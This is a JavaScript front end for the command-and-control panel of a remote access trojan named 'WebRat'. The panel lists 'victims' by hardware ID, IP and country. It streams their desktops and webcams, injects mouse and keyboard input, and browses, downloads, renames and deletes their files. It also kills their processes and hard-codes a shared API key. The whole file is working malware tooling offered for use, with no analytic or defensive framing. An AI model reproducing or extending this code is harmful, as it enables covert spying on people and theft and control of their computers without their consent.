(() => {
  const API_KEY = 'webrat-secret-key-2026';
  const container = document.getElementById('tableContainer');

  let currentTab = 'webrat';
  let currentClientHwid = null;
  let filter = 'all';
  let victimsPollTimer = null;
  let ws = null;
  let activeStream = null;
  let activeStreamId = 0;
  let currentDevices = { monitors: [], cameras: [] };
  let procsTimer = null;
  let frameCount = 0;
  let fpsTimer = null;
  let clientWatchTimer = null;
  let procList = [];
  let mouseEnabled = false;
  let keyboardEnabled = false;
  let procTimeout = null;
  let fmTimeout = null;
  let offlineMisses = 0;
  let _cmdSeq = 0;

  function connectWS() {
    const proto = location.protocol === 'https:' ? 'wss://' : 'ws://';
    ws = new WebSocket(proto + location.host);
    ws.onopen = () => {
      console.log('[WS] open');
      if (currentClientHwid) ws.send(JSON.stringify({ type: 'watch', hwid: currentClientHwid }));
    };
    ws.onmessage = (ev) => {
      let msg; try { msg = JSON.parse(ev.data); } catch { return; }
      if (msg.type === 'frame') {
        if (!activeStream) return;
        if (msg.stream && msg.stream !== activeStream) return;
        frameCount++;
        if (msg.stream === 'remote') {
          const img = document.getElementById('remoteImg');
          if (img) { img.src = 'data:image/jpeg;base64,' + msg.data; img.style.display = 'block'; }
        } else if (msg.stream === 'webcam') {
          const img = document.getElementById('webcamImg');
          if (img) { img.src = 'data:image/jpeg;base64,' + msg.data; img.style.display = 'block'; }
        }
      } else if (msg.type === 'result') {
        console.log('[WS result]', msg.cmd, (msg.data || '').length);
        handleResult(msg);
      }
    };
    ws.onclose = () => setTimeout(connectWS, 2000);
  }
  connectWS();

  function sendWS(obj) {
    if (ws && ws.readyState === 1) {
      obj.key = API_KEY;
      ws.send(JSON.stringify(obj));
    } else {
      console.warn('[WS] not open, drop', obj.cmd);
    }
  }

  function showToast(text) {
    const old = document.querySelector('.toast'); if (old) old.remove();
    const t = document.createElement('div'); t.className = 'toast'; t.textContent = text;
    document.body.appendChild(t);
    setTimeout(() => t.remove(), 3000);
  }

  function formatLastSeen(ts) {
    if (!ts) return '—';
    const d = new Date(ts);
    const dd = String(d.getDate()).padStart(2, '0');
    const mm = String(d.getMonth() + 1).padStart(2, '0');
    const hh = String(d.getHours()).padStart(2, '0');
    const mi = String(d.getMinutes()).padStart(2, '0');
    return `${dd}.${mm} - ${hh}:${mi}`;
  }

  function fileIconSvg(name, isDir) {
    if (isDir) return `<svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M3 7a2 2 0 0 1 2-2h4l2 2h8a2 2 0 0 1 2 2v8a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2V7z"/></svg>`;
    const n = (name || '').toLowerCase();
    if (n.endsWith('.exe')) return `<svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><circle cx="12" cy="12" r="3"/><path d="M19.4 15a1.65 1.65 0 0 0 .33 1.82l.06.06a2 2 0 1 1-2.83 2.83l-.06-.06a1.65 1.65 0 0 0-1.82-.33 1.65 1.65 0 0 0-1 1.51V21a2 2 0 1 1-4 0v-.09a1.65 1.65 0 0 0-1-1.51 1.65 1.65 0 0 0-1.82.33l-.06.06a2 2 0 1 1-2.83-2.83l.06-.06a1.65 1.65 0 0 0 .33-1.82 1.65 1.65 0 0 0-1.51-1H3a2 2 0 1 1 0-4h.09a1.65 1.65 0 0 0 1.51-1 1.65 1.65 0 0 0-.33-1.82l-.06-.06a2 2 0 1 1 2.83-2.83l.06.06a1.65 1.65 0 0 0 1.82.33H9a1.65 1.65 0 0 0 1-1.51V3a2 2 0 1 1 4 0v.09a1.65 1.65 0 0 0 1 1.51 1.65 1.65 0 0 0 1.82-.33l.06-.06a2 2 0 1 1 2.83 2.83l-.06.06a1.65 1.65 0 0 0-.33 1.82V9a1.65 1.65 0 0 0 1.51 1H21a2 2 0 1 1 0 4h-.09a1.65 1.65 0 0 0-1.51 1z"/></svg>`;
    if (n.endsWith('.dll')) return `<svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"/><path d="M14 2v6h6"/></svg>`;
    if (n.endsWith('.txt') || n.endsWith('.log') || n.endsWith('.md')) return `<svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"/><path d="M14 2v6h6M8 13h8M8 17h8M8 9h2"/></svg>`;
    if (n.endsWith('.zip') || n.endsWith('.rar') || n.endsWith('.7z')) return `<svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M21 8v13H3V8M1 3h22v5H1zM10 12h4"/></svg>`;
    if (n.endsWith('.jpg') || n.endsWith('.png') || n.endsWith('.gif') || n.endsWith('.bmp')) return `<svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="3" y="3" width="18" height="18" rx="2"/><circle cx="8.5" cy="8.5" r="1.5"/><path d="M21 15l-5-5L5 21"/></svg>`;
    if (n.endsWith('.mp4') || n.endsWith('.mkv') || n.endsWith('.avi')) return `<svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="2" y="4" width="20" height="16" rx="2"/><path d="M10 9l5 3-5 3z"/></svg>`;
    if (n.endsWith('.mp3') || n.endsWith('.wav') || n.endsWith('.ogg')) return `<svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M9 18V5l12-2v13"/><circle cx="6" cy="18" r="3"/><circle cx="18" cy="16" r="3"/></svg>`;
    return `<svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"/><path d="M14 2v6h6"/></svg>`;
  }

  function formatSize(s) {
    if (s == null || isNaN(s)) return '';
    if (s < 1024) return s + ' B';
    if (s < 1024 * 1024) return (s / 1024).toFixed(1) + ' KB';
    if (s < 1024 * 1024 * 1024) return (s / 1024 / 1024).toFixed(1) + ' MB';
    return (s / 1024 / 1024 / 1024).toFixed(1) + ' GB';
  }

  function startFpsCounter() {
    frameCount = 0; if (fpsTimer) clearInterval(fpsTimer);
    fpsTimer = setInterval(() => {
      const el = document.getElementById('fpsLabel');
      if (el) el.textContent = frameCount + ' fps';
      frameCount = 0;
    }, 1000);
  }
  function stopFpsCounter() {
    if (fpsTimer) { clearInterval(fpsTimer); fpsTimer = null; }
    const el = document.getElementById('fpsLabel'); if (el) el.textContent = '0 fps';
  }

  document.addEventListener('click', (e) => {
    const item = e.target.closest('.lefe-item-wrapper');
    if (!item) return;
    if (item.dataset.tab) {
      setActiveMain(item); switchTab(item.dataset.tab);
    } else if (item.dataset.clientAction) {
      const action = item.dataset.clientAction;
      console.log('[CLICK]', action);
      document.querySelectorAll('#menuClient .lefe-item-wrapper').forEach(x => x.classList.remove('active'));
      item.classList.add('active');
      if (action === 'back') backToMain(); else renderClientSection(action);
    }
  });

  function setActiveMain(el) {
    document.querySelectorAll('#menuMain .lefe-item-wrapper, .bottom-account-wrapper').forEach(x => x.classList.remove('active'));
    el.classList.add('active');
  }

  function stopStreamOnServer() {
    if (currentClientHwid) {
      activeStreamId++;
      sendWS({ type: 'command', id: 'stop-' + (_cmdSeq++), hwid: currentClientHwid, cmd: 'stream_stop', payload: 'all', streamId: activeStreamId });
    }
    activeStream = null; stopFpsCounter();
    ['remoteImg', 'webcamImg'].forEach(id => {
      const img = document.getElementById(id);
      if (img) { img.src = ''; img.style.display = 'none'; }
    });
  }

  function switchTab(tab) {
    currentTab = tab; currentClientHwid = null;
    stopVictimsPoll();
    if (clientWatchTimer) { clearInterval(clientWatchTimer); clientWatchTimer = null; }
    if (procsTimer) { clearInterval(procsTimer); procsTimer = null; }
    stopStreamOnServer();
    sendWS({ type: 'unwatch' });
    if (tab === 'webrat') renderWebRatPage();
    else if (tab === 'userlist') { renderUserList(); startVictimsPoll(); }
    else renderPlaceholder(tab);
  }

  function renderWebRatPage() {
    container.innerHTML = `<div class="page-placeholder"><h1>WebRat</h1><div class="author">made by <b>dodo_paca</b></div><div class="desc">Remote monitoring and administration panel.</div></div>`;
  }
  function renderPlaceholder(name) {
    container.innerHTML = `<div class="page-placeholder"><h1>${name}</h1><div class="desc">In development</div></div>`;
  }
  function startVictimsPoll() { stopVictimsPoll(); fetchVictims(); victimsPollTimer = setInterval(fetchVictims, 2000); }
  function stopVictimsPoll() { if (victimsPollTimer) { clearInterval(victimsPollTimer); victimsPollTimer = null; } }

  function renderUserList() {
    container.innerHTML = `<div class="filter-bar">
      <button class="filter-btn active" data-filter="all">All</button>
      <button class="filter-btn" data-filter="online">Online</button>
      <button class="filter-btn" data-filter="offline">Offline</button>
    </div><div id="tableWrap"></div>`;
    document.querySelectorAll('.filter-btn').forEach(btn => {
      btn.addEventListener('click', () => {
        filter = btn.dataset.filter;
        document.querySelectorAll('.filter-btn').forEach(b => b.classList.remove('active'));
        btn.classList.add('active'); fetchVictims();
      });
    });
    fetchVictims();
  }

  async function fetchVictims() {
    if (currentTab !== 'userlist') return;
    let data = []; try { const r = await fetch('/api/victims'); data = await r.json(); } catch {}
    const filtered = data.filter(v => filter === 'all' ? true : (v.status || 'offline') === filter);
    const wrap = document.getElementById('tableWrap'); if (!wrap) return;
    const rows = filtered.map(v => {
      const st = (v.status || 'offline') === 'online' ? 'online' : 'offline';
      const flag = v.countryCode ? `<img class="flag" src="https://flagcdn.com/24x18/${v.countryCode}.png">` : '';
      return `<tr class="user-row" data-hwid="${v.hwid}">
        <td><span class="pc-status ${st}"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="2" y="3" width="20" height="14" rx="2"/><path d="M8 21h8M12 17v4"/></svg></span></td>
        <td>${v.hwid || 'N/A'}</td><td>${v.pcName || ''}</td><td>${v.ip || ''}</td>
        <td>${flag}${v.country || ''}</td><td>${v.os || ''}</td><td>${formatLastSeen(v.lastSeen)}</td></tr>`;
    }).join('');
    wrap.innerHTML = `<table class="user-list-table"><thead><tr><th></th><th>HWID</th><th>PC Name</th><th>IP</th><th>Country</th><th>OS</th><th>Last Online</th></tr></thead><tbody>${rows || `<tr><td colspan="7" style="text-align:center;color:#666;padding:24px;">No clients</td></tr>`}</tbody></table>`;
    wrap.querySelectorAll('.user-row').forEach(tr => tr.addEventListener('click', () => openClientMenu(tr.dataset.hwid)));
  }

  async function openClientMenu(hwid) {
    currentClientHwid = hwid; stopVictimsPoll(); offlineMisses = 0;
    const menuMain = document.getElementById('menuMain');
    const menuClient = document.getElementById('menuClient');
    if (menuMain) menuMain.style.display = 'none';
    if (menuClient) {
      menuClient.style.display = 'flex';
      menuClient.style.flexDirection = 'column';
      menuClient.style.gap = '2px';
      menuClient.querySelectorAll('.lefe-item-wrapper').forEach(x => x.classList.remove('active'));
      const backBtn = menuClient.querySelector('[data-client-action="back"]');
      if (backBtn) backBtn.classList.add('active');
    }
    sendWS({ type: 'watch', hwid });
    try {
      const r = await fetch('/api/victims'); const list = await r.json();
      const c = list.find(x => x.hwid === hwid);
      if (c && c.devices) currentDevices = c.devices || { monitors: [], cameras: [] };
    } catch {}
    container.innerHTML = `<div class="page-placeholder"><h1>${hwid}</h1><div class="desc">Select an action</div></div>`;

    if (clientWatchTimer) clearInterval(clientWatchTimer);
    clientWatchTimer = setInterval(async () => {
      try {
        const r = await fetch('/api/victims'); const list = await r.json();
        const c = list.find(x => x.hwid === hwid);
        if (!c || c.status !== 'online') {
          offlineMisses++;
          if (offlineMisses >= 3) {
            clearInterval(clientWatchTimer); clientWatchTimer = null;
            showToast('Client disconnected'); backToMain();
          }
        } else offlineMisses = 0;
      } catch {}
    }, 500);
  }

  function backToMain() {
    if (clientWatchTimer) { clearInterval(clientWatchTimer); clientWatchTimer = null; }
    stopStreamOnServer(); sendWS({ type: 'unwatch' });
    currentClientHwid = null;
    if (procsTimer) { clearInterval(procsTimer); procsTimer = null; }
    if (procTimeout) { clearTimeout(procTimeout); procTimeout = null; }
    if (fmTimeout) { clearTimeout(fmTimeout); fmTimeout = null; }
    const menuMain = document.getElementById('menuMain');
    const menuClient = document.getElementById('menuClient');
    if (menuClient) menuClient.style.display = 'none';
    if (menuMain) { menuMain.style.display = 'flex'; menuMain.style.flexDirection = 'column'; menuMain.style.gap = '2px'; }
    switchTab('userlist');
  }

  function renderClientSection(action) {
    console.log('[RENDER]', action);
    if (procsTimer) { clearInterval(procsTimer); procsTimer = null; }
    if (procTimeout) { clearTimeout(procTimeout); procTimeout = null; }
    if (fmTimeout) { clearTimeout(fmTimeout); fmTimeout = null; }
    procList = [];
    window._fmItems = [];
    if (action !== 'remote' && action !== 'webcam') {
      stopStreamOnServer();
    }

    if (action === 'remote') {
      const monitors = currentDevices.monitors || [];
      const opts = monitors.length
        ? monitors.map(m => `<option value="${m.id}">Monitor ${m.id} (${m.width}x${m.height})</option>`).join('')
        : `<option value="0">Primary monitor</option>`;
      container.innerHTML = `
        <div class="command-panel">
          <h2>Remote desktop</h2>
          <div class="subtitle">Client: ${currentClientHwid}</div>
          <div class="toolbar-row">
            <select id="monitorSelect">${opts}</select>
            <label class="switch"><input type="checkbox" id="remoteToggle"><span class="slider"></span></label>
            <span class="switch-label">Stream</span>
            <span class="fps-label" id="fpsLabel">0 fps</span>
            <label class="switch"><input type="checkbox" id="mouseToggle"><span class="slider"></span></label>
            <span class="switch-label">Mouse</span>
            <label class="switch"><input type="checkbox" id="keyboardToggle"><span class="slider"></span></label>
            <span class="switch-label">Keyboard</span>
          </div>
          <div class="stream-wrap" id="remoteWrap">
            <span class="stream-empty" id="remoteEmpty">Stream is off</span>
            <img id="remoteImg" style="display:none;">
          </div>
        </div>`;
      const toggle = document.getElementById('remoteToggle');
      const select = document.getElementById('monitorSelect');
      const img = document.getElementById('remoteImg');
      const mouseToggle = document.getElementById('mouseToggle');
      const keyboardToggle = document.getElementById('keyboardToggle');
      toggle.checked = false; mouseToggle.checked = false; keyboardToggle.checked = false;
      mouseEnabled = false; keyboardEnabled = false;

      toggle.addEventListener('change', () => {
        const empty = document.getElementById('remoteEmpty');
        if (toggle.checked) {
          activeStream = 'remote'; activeStreamId++;
          empty.style.display = 'none'; img.style.display = 'block'; img.src = '';
          sendWS({ type: 'command', id: 'start-' + (_cmdSeq++), hwid: currentClientHwid, cmd: 'stream_start', payload: JSON.stringify({ stream: 'remote', device: select.value }), streamId: activeStreamId });
          startFpsCounter();
        } else { stopStreamOnServer(); empty.style.display = 'block'; }
      });
      mouseToggle.addEventListener('change', () => { mouseEnabled = mouseToggle.checked; });
      keyboardToggle.addEventListener('change', () => { keyboardEnabled = keyboardToggle.checked; });

      img.addEventListener('click', (e) => {
        if (!mouseEnabled) return;
        const rect = img.getBoundingClientRect();
        const x = Math.round((e.clientX - rect.left) * img.naturalWidth / rect.width);
        const y = Math.round((e.clientY - rect.top) * img.naturalHeight / rect.height);
        sendWS({ type: 'command', id: 'mouse-' + (_cmdSeq++), hwid: currentClientHwid, cmd: 'mouse', payload: JSON.stringify({ type: 'click', x, y, button: 'left' }) });
      });
      img.addEventListener('dblclick', (e) => {
        if (!mouseEnabled) return;
        const rect = img.getBoundingClientRect();
        const x = Math.round((e.clientX - rect.left) * img.naturalWidth / rect.width);
        const y = Math.round((e.clientY - rect.top) * img.naturalHeight / rect.height);
        sendWS({ type: 'command', id: 'mouse-' + (_cmdSeq++), hwid: currentClientHwid, cmd: 'mouse', payload: JSON.stringify({ type: 'dblclick', x, y, button: 'left' }) });
      });
      img.addEventListener('contextmenu', (e) => {
        e.preventDefault();
        if (!mouseEnabled) return;
        const rect = img.getBoundingClientRect();
        const x = Math.round((e.clientX - rect.left) * img.naturalWidth / rect.width);
        const y = Math.round((e.clientY - rect.top) * img.naturalHeight / rect.height);
        sendWS({ type: 'command', id: 'mouse-' + (_cmdSeq++), hwid: currentClientHwid, cmd: 'mouse', payload: JSON.stringify({ type: 'click', x, y, button: 'right' }) });
      });
      img.addEventListener('wheel', (e) => {
        e.preventDefault();
        if (!mouseEnabled) return;
        sendWS({ type: 'command', id: 'mouse-' + (_cmdSeq++), hwid: currentClientHwid, cmd: 'mouse', payload: JSON.stringify({ type: 'wheel', delta: e.deltaY > 0 ? -1 : 1 }) });
      }, { passive: false });

      document.addEventListener('keydown', keyHandler);
      function keyHandler(e) {
        if (!keyboardEnabled) return;
        if (currentTab !== 'userlist' || activeStream !== 'remote') return;
        if (e.repeat) return;
        sendWS({ type: 'command', id: 'key-' + (_cmdSeq++), hwid: currentClientHwid, cmd: 'keyboard', payload: JSON.stringify({ type: 'key', code: e.keyCode, down: true }) });
      }
    } else if (action === 'webcam') {
      const cams = currentDevices.cameras || [];
      const opts = cams.length
        ? cams.map((c, i) => `<option value="${i}">${c.name || ('Camera ' + i)}</option>`).join('')
        : `<option value="" disabled>No cameras</option>`;
      container.innerHTML = `
        <div class="command-panel">
          <h2>Webcam</h2>
          <div class="subtitle">Client: ${currentClientHwid}</div>
          <div class="toolbar-row">
            <select id="cameraSelect">${opts}</select>
            <label class="switch"><input type="checkbox" id="webcamToggle" ${cams.length ? '' : 'disabled'}><span class="slider"></span></label>
            <span class="switch-label">Stream</span>
            <span class="fps-label" id="fpsLabel">0 fps</span>
          </div>
          <div class="stream-wrap" id="webcamWrap">
            <span class="stream-empty" id="webcamEmpty">${cams.length ? 'Stream is off' : 'No camera detected'}</span>
            <img id="webcamImg" style="display:none;">
          </div>
        </div>`;
      const toggle = document.getElementById('webcamToggle');
      const select = document.getElementById('cameraSelect');
      const img = document.getElementById('webcamImg');
      toggle.checked = false;
      toggle.addEventListener('change', () => {
        const empty = document.getElementById('webcamEmpty');
        if (toggle.checked) {
          activeStream = 'webcam'; activeStreamId++;
          empty.style.display = 'none'; img.style.display = 'block'; img.src = '';
          sendWS({ type: 'command', id: 'start-' + (_cmdSeq++), hwid: currentClientHwid, cmd: 'stream_start', payload: JSON.stringify({ stream: 'webcam', device: select.value }), streamId: activeStreamId });
          startFpsCounter();
        } else { stopStreamOnServer(); empty.style.display = 'block'; }
      });
    } else if (action === 'processes') {
      container.innerHTML = `
        <div class="command-panel" style="height:100%;">
          <h2>Processes</h2>
          <div class="subtitle">Client: ${currentClientHwid} — auto refresh</div>
          <div class="toolbar-row" style="margin-bottom:8px;">
            <input id="procSearch" placeholder="Search process..." style="flex:1;">
          </div>
          <div class="result-box" id="procResult">Loading…</div>
        </div>`;
      document.getElementById('procSearch').addEventListener('input', renderProcTable);
      const refresh = () => {
        sendWS({ type: 'command', id: 'proc-' + (_cmdSeq++), hwid: currentClientHwid, cmd: 'processes', payload: '' });
        if (procTimeout) clearTimeout(procTimeout);
        procTimeout = setTimeout(() => {
          const box = document.getElementById('procResult');
          if (box && procList.length === 0) box.textContent = 'No response from client';
        }, 5000);
      };
      refresh();
      procsTimer = setInterval(refresh, 2000);
    } else if (action === 'files') {
      container.innerHTML = `
        <div class="command-panel" style="height:100%;">
          <h2>File manager</h2>
          <div class="subtitle">Client: ${currentClientHwid}</div>
          <div class="toolbar-row">
            <input id="fmPath" value="C:\\" style="flex:1;">
          </div>
          <div class="toolbar-row" style="margin-bottom:8px;">
            <input id="fmSearch" placeholder="Search in folder..." style="flex:1;">
          </div>
          <div class="fm-list" id="fmList"><div class="fm-item"><span class="name" style="color:#666;">Loading…</span></div></div>
        </div>`;
      document.getElementById('fmPath').addEventListener('keydown', (e) => { if (e.key === 'Enter') listDir(e.target.value); });
      document.getElementById('fmSearch').addEventListener('input', () => renderFmList());
      listDir('C:\\');
    }
  }

  function listDir(path) {
    const box = document.getElementById('fmList');
    if (box) box.innerHTML = `<div class="fm-item"><span class="name" style="color:#666;">Loading…</span></div>`;
    sendWS({ type: 'command', id: 'fm-' + (_cmdSeq++), hwid: currentClientHwid, cmd: 'files_list', payload: path });
    if (fmTimeout) clearTimeout(fmTimeout);
    fmTimeout = setTimeout(() => {
      const b = document.getElementById('fmList');
      if (b && b.textContent.includes('Loading')) b.innerHTML = `<div class="fm-item"><span class="name" style="color:#f55;">No response from client</span></div>`;
    }, 5000);
  }

  function renderProcTable() {
    const box = document.getElementById('procResult');
    if (!box) return;
    const q = (document.getElementById('procSearch')?.value || '').toLowerCase();
    const filtered = procList.filter(p => !q || (p.name || '').toLowerCase().includes(q));
    if (filtered.length === 0) {
      box.innerHTML = `<div style="padding:12px;color:#666;">No processes</div>`;
      return;
    }
    box.innerHTML = `<table class="proc-table"><thead><tr><th>Process</th><th>PID</th></tr></thead><tbody>${filtered.map(p => `<tr data-pid="${p.pid}" data-name="${p.name}" data-path="${p.path || ''}"><td>${p.name}</td><td>${p.pid}</td></tr>`).join('')}</tbody></table>`;
    box.querySelectorAll('tbody tr').forEach(tr => {
      tr.addEventListener('contextmenu', (e) => {
        e.preventDefault();
        openProcContext(e.clientX, e.clientY, tr.dataset.pid, tr.dataset.path);
      });
    });
  }

  function renderFmList() {
    const box = document.getElementById('fmList'); if (!box) return;
    const items = window._fmItems || [];
    const q = (document.getElementById('fmSearch')?.value || '').toLowerCase();
    const filtered = items.filter(it => !q || (it.name || '').toLowerCase().includes(q));
    if (filtered.length === 0) { box.innerHTML = `<div class="fm-item"><span class="name" style="color:#666;">Empty folder</span></div>`; return; }
    box.innerHTML = filtered.map(it => `
      <div class="fm-item ${it.isDir ? 'sort-dir' : ''}" data-name="${it.name}" data-dir="${it.isDir ? '1' : '0'}">
        <span class="icon">${fileIconSvg(it.name, it.isDir)}</span>
        <span class="name">${it.name}</span>
        <span class="size">${it.isDir ? '' : formatSize(Number(it.size))}</span>
      </div>`).join('');
    box.querySelectorAll('.fm-item').forEach(el => {
      el.addEventListener('click', () => {
        if (el.dataset.dir !== '1') return;
        const cur = document.getElementById('fmPath').value;
        const next = cur.endsWith('\\') ? cur + el.dataset.name : cur + '\\' + el.dataset.name;
        document.getElementById('fmPath').value = next;
        listDir(next);
      });
      el.addEventListener('contextmenu', (e) => {
        e.preventDefault();
        openFmContext(e.clientX, e.clientY, el.dataset.name, el.dataset.dir === '1');
      });
    });
  }

  function handleResult(msg) {
    if (String(msg.cmd || '').trim() === 'processes') {
      if (procTimeout) { clearTimeout(procTimeout); procTimeout = null; }
      try { procList = typeof msg.data === 'string' ? JSON.parse(msg.data) : (msg.data || []); }
      catch { procList = []; }
      if (document.getElementById('procResult')) {
        renderProcTable();
      } else {
        setTimeout(renderProcTable, 50);
      }
    } else if (String(msg.cmd || '').trim() === 'files_list') {
      if (fmTimeout) { clearTimeout(fmTimeout); fmTimeout = null; }
      try { window._fmItems = typeof msg.data === 'string' ? JSON.parse(msg.data) : (msg.data || []); }
      catch { window._fmItems = []; }
      window._fmItems.sort((a, b) => {
        if (a.isDir !== b.isDir) return a.isDir ? -1 : 1;
        return a.name.localeCompare(b.name);
      });
      renderFmList();
    } else if (msg.cmd === 'files_delete' || msg.cmd === 'files_rename' || msg.cmd === 'files_download' || msg.cmd === 'kill_process') {
      if (msg.data === 'error') showToast('Error: ' + msg.cmd);
      if (msg.cmd === 'files_download' && msg.data && msg.data !== 'error') {
        try {
          const bin = atob(msg.data);
          const bytes = new Uint8Array(bin.length);
          for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
          const blob = new Blob([bytes]);
          const a = document.createElement('a');
          a.href = URL.createObjectURL(blob);
          a.download = msg.name || 'file.bin';
          a.click();
        } catch (e) { showToast('Download error'); }
      }
      const cur = document.getElementById('fmPath')?.value;
      if (cur) listDir(cur);
    }
  }

  let fmCtx = null;
  function openFmContext(x, y, name, isDir) {
    closeCtx();
    const cur = document.getElementById('fmPath').value;
    const full = cur.endsWith('\\') ? cur + name : cur + '\\' + name;
    fmCtx = document.createElement('div');
    fmCtx.className = 'fm-context';
    fmCtx.style.left = x + 'px'; fmCtx.style.top = y + 'px';
    fmCtx.innerHTML = `<div data-act="download">Download</div><div data-act="rename">Rename</div><div data-act="delete">Delete</div>`;
    document.body.appendChild(fmCtx);
    fmCtx.querySelectorAll('div').forEach(d => d.addEventListener('click', () => {
      const act = d.dataset.act;
      if (act === 'delete') {
        if (confirm('Delete ' + name + '?')) sendWS({ type: 'command', id: 'fm-' + (_cmdSeq++), hwid: currentClientHwid, cmd: 'files_delete', payload: full });
      } else if (act === 'rename') {
        const newName = prompt('New name:', name);
        if (newName) sendWS({ type: 'command', id: 'fm-' + (_cmdSeq++), hwid: currentClientHwid, cmd: 'files_rename', payload: JSON.stringify({ from: full, to: cur + '\\' + newName }) });
      } else if (act === 'download') {
        sendWS({ type: 'command', id: 'fm-' + (_cmdSeq++), hwid: currentClientHwid, cmd: 'files_download', payload: full });
      }
      closeCtx();
    }));
    setTimeout(() => document.addEventListener('click', closeCtx, { once: true }), 50);
  }

  function openProcContext(x, y, pid, path) {
    closeCtx();
    fmCtx = document.createElement('div');
    fmCtx.className = 'fm-context';
    fmCtx.style.left = x + 'px'; fmCtx.style.top = y + 'px';
    fmCtx.innerHTML = `<div data-act="kill">Kill process</div><div data-act="copy">Copy PID</div><div data-act="openloc">Open File location</div>`;
    document.body.appendChild(fmCtx);
    fmCtx.querySelectorAll('div').forEach(d => d.addEventListener('click', () => {
      const act = d.dataset.act;
      if (act === 'kill') sendWS({ type: 'command', id: 'kill-' + (_cmdSeq++), hwid: currentClientHwid, cmd: 'kill_process', payload: pid });
      else if (act === 'copy') navigator.clipboard?.writeText(pid);
      else if (act === 'openloc') {
        if (path) {
          const dir = path.replace(/[^\\]+$/, '');
          const filesBtn = document.querySelector('#menuClient [data-client-action="files"]');
          if (filesBtn) filesBtn.click();
          setTimeout(() => {
            const inp = document.getElementById('fmPath'); if (inp) inp.value = dir;
            listDir(dir);
          }, 200);
        } else showToast('Path unknown');
      }
      closeCtx();
    }));
    setTimeout(() => document.addEventListener('click', closeCtx, { once: true }), 50);
  }
  function closeCtx() { if (fmCtx) { fmCtx.remove(); fmCtx = null; } }

  switchTab('webrat');
})();
